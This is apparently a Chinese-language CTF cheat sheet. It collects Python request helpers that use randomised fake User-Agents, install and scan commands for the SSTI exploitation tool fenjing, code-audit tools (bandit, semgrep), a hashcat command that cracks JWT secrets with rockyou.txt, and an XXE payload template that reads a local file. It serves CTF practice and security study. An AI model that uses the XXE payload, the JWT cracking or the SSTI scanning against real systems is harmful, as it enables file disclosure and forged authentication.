# CVE



## 1. file_get_contents()利用

### 1.1 CVE-2024-2961



# 脚本库



## 爬虫



### 1. 同步

#### 1.1 requests

```python
import requests
import fake_useragent
from requests import Response

request = requests

"""
Sync Get By Request
:param uri uri
:param params params
:param data data
:param headers headers
:return response | None
"""
def getByRequests(
        uri: str,
        params: dict | None = None,
        data: dict | None = None,
        headers: dict | None = None
) -> Response:
    if headers is None: headers = {"User-Agent": fake_useragent.UserAgent().random}
    return request.get(
        url=uri,
        params=params,
        data=data,
        headers = headers
    )

"""
Sync Post By Request
:param uri uri
:param params params
:param data data
:param headers headers
:return response | None
"""
def postByRequests(
        uri: str,
        data: dict | None = None,
        params: dict | None = None,
        headers: dict | None = None
) -> Response:
    if headers is None: headers = {"User-Agent": fake_useragent.UserAgent().random}
    return request.post(
        url=uri,
        params=params,
        data=data,
        headers=headers
    )
```

#### 1.2 session

```python
import requests
import fake_useragent
from requests import Response

session = requests.Session()

"""
Sync Get By Session
:param uri uri
:param params params
:param data data
:param headers headers
:return response | None
"""
def getBySession(
        uri: str,
        params: dict | None = None,
        data: dict | None = None,
        headers: dict | None = None
) -> Response:
    if headers is None: headers = {"User-Agent": fake_useragent.UserAgent().random}
    return session.get(
        url=uri,
        params=params,
        data=data,
        headers=headers
    )

"""
Sync Post By Session
:param uri uri
:param params params
:param data data
:param headers headers
:return response | None
"""
def postBySession(
        uri: str,
        data: dict | None = None,
        params: dict | None = None,
        headers: dict | None = None
) -> Response:
    if headers is None: headers = {"User-Agent": fake_useragent.UserAgent().random}
    return session.post(
        url=uri,
        params=params,
        data=data,
        headers=headers
    )
```

### 2. 异步

```python
import aiohttp
import fake_useragent
from aiohttp import ClientError, ClientResponse, ClientTimeout

"""
Async Get By Session
:param uri uri
:param params params
:param data data
:param headers headers
:param session session
:param timeout timeout
:param attempts attempts
:return: response | None
"""
async def async_get(
        uri: str,
        params: dict | None = None,
        data: dict | None = None,
        headers: dict | None = None,
        session: aiohttp.ClientSession = None,
        timeout: int = 60,
        attempts: int = 10
) -> ClientResponse | None:
    
    if headers is None: headers = {"User-Agent": fake_useragent.UserAgent().random}

    if session is not None:
        for attempt in range(attempts):
            try:
                async with session.get(
                        url=uri,
                        params=params,
                        data=data,
                        headers=headers,
                        timeout=ClientTimeout(total=timeout)
                ) as response:
                    response._body = await response.read()
                    response._body_cache = True
                    return response
            except ClientError as clientError:
                if attempt + 1 == attempts:
                    print(f"{clientError}")

    else:
        async with aiohttp.ClientSession() as clientSession:
            for attempt in range(attempts):
                try:
                    async with clientSession.get(
                            url=uri,
                            params=params,
                            data=data,
                            headers=headers,
                            timeout=ClientTimeout(total=timeout)
                    ) as response:
                        response._body = await response.read()
                        response._body_cache = True
                        return response
                except ClientError as clientError:
                    if attempt + 1 == attempts:
                        print(f"{clientError}")

    return None

"""
Async Post By Session
:param uri uri
:param params params
:param data data
:param headers headers
:param session session
:param timeout timeout
:param attempts attempts
:return: response | None
"""
async def async_post(
        uri: str,
        params: dict | None = None,
        data: dict | None = None,
        headers: dict | None = None,
        session: aiohttp.ClientSession = None,
        timeout: int = 60,
        attempts: int = 10
) -> ClientResponse | None:
    
    if headers is None: headers = {"User-Agent": fake_useragent.UserAgent().random}

    if session is not None:
        for attempt in range(attempts):
            try:
                async with session.post(
                        url=uri,
                        params=params,
                        data=data,
                        headers=headers,
                        timeout=ClientTimeout(total=timeout)
                ) as response:
                    response._body = await response.read()
                    response._body_cache = True
                    return response
            except ClientError as clientError:
                if attempt + 1 == attempts:
                    print(f"{clientError}")

    else:
        async with aiohttp.ClientSession() as clientSession:
            for attempt in range(attempts):
                try:
                    async with clientSession.post(
                            url=uri,
                            params=params,
                            data=data,
                            headers=headers,
                            timeout=ClientTimeout(total=timeout)
                    ) as response:
                        response._body = await response.read()
                        response._body_cache = True
                        return response
                except ClientError as clientError:
                    if attempt + 1 == attempts:
                        print(f"{clientError}")

    return None
```



# 工具库



## SSTI



### fenjing



#### 1. 安装

```shell
pip install fenjing
```



#### 2. 使用

##### 2.1 页面

```shell
fenjing webui
```



##### 2.2 命令行

```shell
fenjing scan --url <url>
```



## 代码审计



### mikmbr（Python）



#### 1. 安装

```shell
pip install mikmbr
```



#### 2. 使用

```shell
mikmbr scan app.py
```



### bandit（Python）



#### 1. 安装

```shell
pip install bandit
```



#### 2. 使用

```shell
bandit -r 代码文件/目录
```



### semgrep（PHP）



#### 1. 安装

```shell
pip install semgrep
```

```shell
semgrep --config p/php --metrics=off ./
```

```shell
semgrep --config ./my-rules.yml --metrics=off ./src
```



#### 2. 使用

##### 2.1 目录

```shell
semgrep scan --config p/php --metrics=off ./src
```

##### 2.2 文件

```shell
semgrep scan --config p/php --metrics=off index.php
```

##### 2.3 多规则集

```shell
semgrep scan --config p/php --config p/security-audit --config p/owasp-top-ten --metrics=off ./src
```

##### 2.4 仅 .php

```shell
semgrep scan --config p/php --metrics=off --include="*.php" ./src
```



# JWT



## 爆破Secret-Key



### 1. HashCat

#### 1.1 爆破

```shell
hashcat -m 16500 -a 0 jwt.txt rockyou.txt
```



#### 1.2 查看

```shell
hashcat -m 16500 jwt.txt --show
```



# XXE



## 1. 模板

```xml
<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE note [
<!ENTITY xxe SYSTEM "file:///flag">
]>
<user><username>&xxe;</username><password>123456</password></user>
```
